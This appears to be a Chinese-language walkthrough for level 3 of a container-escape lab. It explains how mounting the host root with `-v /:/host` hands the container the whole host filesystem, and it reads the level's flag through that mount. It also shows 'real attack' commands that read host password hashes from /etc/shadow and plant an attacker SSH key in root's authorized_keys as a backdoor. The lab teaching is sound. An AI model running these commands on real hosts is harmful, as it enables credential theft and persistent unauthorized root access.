# 第 3 关 · 讲解

## 原理

绑定挂载（bind mount）就是把宿主机的某个路径直接映射进容器，中间没有任何隔离层。容器对这个路径的读写，就是对宿主机那个真实路径的读写。

所以 `-v /:/host` 等于把整台宿主机的文件系统交给了容器。这里不涉及任何漏洞，也不需要 `--privileged` 或额外能力——隔离从一开始就没加在这条路径上。这也是它危险的地方：看起来人畜无害的一个启动参数，实际等于宿主机 root。

即使写成只读 `-v /:/host:ro`，容器仍能**读**走 `/etc/shadow`、SSH 私钥、云厂商凭据等，照样是严重泄漏。

## 利用步骤

1. 确认宿主机根目录挂在哪里：

   ```bash
   ls /host
   ```

2. 直接按宿主机的真实路径读 flag：

   ```bash
   cat /host/opt/escape-lab/flags/03
   ```

就这么简单。真实攻击里顺手还会做：

```bash
head -2 /host/etc/shadow                         # 宿主账号哈希
echo 'ssh-ed25519 AAAA... attacker' >> /host/root/.ssh/authorized_keys   # 留后门（示意）
```

## 本地实测

这一关在做的时候**实际跑通**：容器以 `-v /:/host` 启动、无任何特权，`cat /host/opt/escape-lab/flags/03` 直接读到了宿主机 flag。`solve.sh` 用的就是这一条。
